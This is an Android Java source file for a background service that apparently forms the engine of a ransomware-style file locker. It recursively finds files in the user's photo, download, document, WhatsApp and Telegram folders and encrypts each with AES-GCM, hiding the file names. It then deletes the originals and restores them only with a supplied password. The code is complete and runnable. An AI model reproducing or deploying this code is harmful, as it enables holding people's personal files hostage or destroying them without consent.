package com.venice.pesadilla;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.Environment;
import android.os.IBinder;
import android.util.Base64;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

import javax.crypto.Cipher;
import javax.crypto.CipherInputStream;
import javax.crypto.CipherOutputStream;
import javax.crypto.SecretKey;
import javax.crypto.spec.GCMParameterSpec;

public class CifradoService extends Service {

    public static final String ACCION = "accion";
    public static final String CIFRAR = "cifrar";
    public static final String DESCIFRAR = "descifrar";
    public static final String EXTRA_CLAVE = "clave";

    public static volatile String progreso = "";
    public static volatile boolean trabajando = false;

    private static final byte[] MAGIA = {'P', 'S', 'D', '1'};
    private static final long MAX_BYTES = 30L * 1024 * 1024;
    private static final String CANAL = "cifrado";
    private static final int NOTIF = 2;

    private final AtomicInteger hechos = new AtomicInteger();
    private SecretKey llave;
    private ExecutorService pool;

    @Override
    public IBinder onBind(Intent i) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null) return START_NOT_STICKY;
        final String accion = intent.getStringExtra(ACCION);
        final String clave = intent.getStringExtra(EXTRA_CLAVE);
        if (accion == null || clave == null) return START_NOT_STICKY;

        trabajando = true;
        hechos.set(0);
        progreso = "Preparando...";
        notificacion();
        pool = Executors.newFixedThreadPool(2);

        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    SharedPreferences p = getSharedPreferences("p", MODE_PRIVATE);
                    byte[] salt = Base64.decode(p.getString("salt", ""), Base64.NO_WRAP);
                    llave = Cripto.derivar(clave, salt);

                    final List<File> archivos = new ArrayList<>();
                    boolean cifrando = CIFRAR.equals(accion);
                    for (File raiz : raices()) recorrer(raiz, archivos, cifrando);

                    progreso = "0 / " + archivos.size();

                    for (final File f : archivos) {
                        pool.execute(new Runnable() {
                            @Override
                            public void run() {
                                try {
                                    if (CIFRAR.equals(accion)) cifrar(f);
                                    else descifrar(f);
                                } catch (Exception ignored) {
                                }
                                progreso = hechos.incrementAndGet() + " / " + archivos.size();
                            }
                        });
                    }

                    pool.shutdown();
                    pool.awaitTermination(3, TimeUnit.HOURS);
                    progreso = CIFRAR.equals(accion) ? "CIFRADO COMPLETO" : "DESCIFRADO COMPLETO";
                } catch (Exception e) {
                    progreso = "ERROR: " + e.getClass().getSimpleName();
                }
                trabajando = false;
                stopForeground(true);
                stopSelf();
            }
        }).start();

        return START_NOT_STICKY;
    }

    private void notificacion() {
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(
                    CANAL, "Cifrado", NotificationManager.IMPORTANCE_LOW);
            ch.setSound(null, null);
            nm.createNotificationChannel(ch);
        }
        Notification.Builder nb = Build.VERSION.SDK_INT >= 26
                ? new Notification.Builder(this, CANAL)
                : new Notification.Builder(this);
        Notification n = nb
                .setContentTitle("Cifrando archivos...")
                .setContentText("No cierres la aplicacion")
                .setSmallIcon(android.R.drawable.ic_lock_lock)
                .setOngoing(true)
                .build();
        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(NOTIF, n,
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                            | ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PLAYBACK);
        } else {
            startForeground(NOTIF, n);
        }
    }

    private List<File> raices() {
        List<File> l = new ArrayList<>();
        File sd = Environment.getExternalStorageDirectory();
        String[] nombres = {"DCIM", "Pictures", "Download", "Documents", "Music",
                "Movies", "Videos", "WhatsApp", "Telegram", "Podcasts", "Recordings"};
        for (String n : nombres) {
            File f = new File(sd, n);
            if (f.isDirectory()) l.add(f);
        }
        File media = new File(sd, "Android/media");
        if (media.isDirectory()) l.add(media);
        return l;
    }

    private void recorrer(File dir, List<File> out, boolean cifrando) {
        File[] hijos = dir.listFiles();
        if (hijos == null) return;
        for (File f : hijos) {
            String nombre = f.getName();
            if (nombre.startsWith(".")) continue;
            if (f.isDirectory()) {
                recorrer(f, out, cifrando);
                continue;
            }
            if (cifrando) {
                if (nombre.endsWith(".psd")) continue;
                if (f.length() == 0 || f.length() > MAX_BYTES) continue;
                out.add(f);
            } else if (nombre.endsWith(".psd")) {
                out.add(f);
            }
        }
    }

    private static void leerTodo(InputStream in, byte[] dst) throws Exception {
        int off = 0;
        while (off < dst.length) {
            int n = in.read(dst, off, dst.length - off);
            if (n <= 0) throw new Exception("fin");
            off += n;
        }
    }

    private void cifrar(File src) throws Exception {
        String nombre = src.getName();
        File dst = new File(src.getParentFile(), nombre + ".psd");
        byte[] ivN = Cripto.azar(12);
        byte[] ivD = Cripto.azar(12);

        Cipher cn = Cipher.getInstance("AES/GCM/NoPadding");
        cn.init(Cipher.ENCRYPT_MODE, llave, new GCMParameterSpec(128, ivN));
        byte[] encNombre = cn.doFinal(nombre.getBytes("UTF-8"));

        FileOutputStream out = new FileOutputStream(dst);
        try {
            out.write(MAGIA);
            out.write(12);
            out.write(ivN);
            out.write((encNombre.length >> 8) & 0xFF);
            out.write(encNombre.length & 0xFF);
            out.write(encNombre);
            out.write(ivD);

            Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
            c.init(Cipher.ENCRYPT_MODE, llave, new GCMParameterSpec(128, ivD));
            CipherOutputStream cos = new CipherOutputStream(out, c);
            FileInputStream in = new FileInputStream(src);
            byte[] buf = new byte[65536];
            int n;
            while ((n = in.read(buf)) > 0) cos.write(buf, 0, n);
            in.close();
            cos.close();
        } finally {
            try { out.close(); } catch (Exception ignored) {}
        }
        src.delete();
    }

    private void descifrar(File src) throws Exception {
        FileInputStream in = new FileInputStream(src);
        try {
            byte[] magia = new byte[4];
            leerTodo(in, magia);
            if (!Arrays.equals(magia, MAGIA)) return;

            int l = in.read();
            byte[] ivN = new byte[l];
            leerTodo(in, ivN);
            int len = (in.read() << 8) | in.read();
            byte[] encNombre = new byte[len];
            leerTodo(in, encNombre);

            Cipher cn = Cipher.getInstance("AES/GCM/NoPadding");
            cn.init(Cipher.DECRYPT_MODE, llave, new GCMParameterSpec(128, ivN));
            String nombre = new String(cn.doFinal(encNombre), "UTF-8");

            byte[] ivD = new byte[12];
            leerTodo(in, ivD);

            File dst = new File(src.getParentFile(), nombre);
            Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
            c.init(Cipher.DECRYPT_MODE, llave, new GCMParameterSpec(128, ivD));
            CipherInputStream cis = new CipherInputStream(in, c);
            FileOutputStream out = new FileOutputStream(dst);
            byte[] buf = new byte[65536];
            int n;
            while ((n = cis.read(buf)) > 0) out.write(buf, 0, n);
            out.close();
            cis.close();
        } finally {
            try { in.close(); } catch (Exception ignored) {}
        }
        src.delete();
    }
}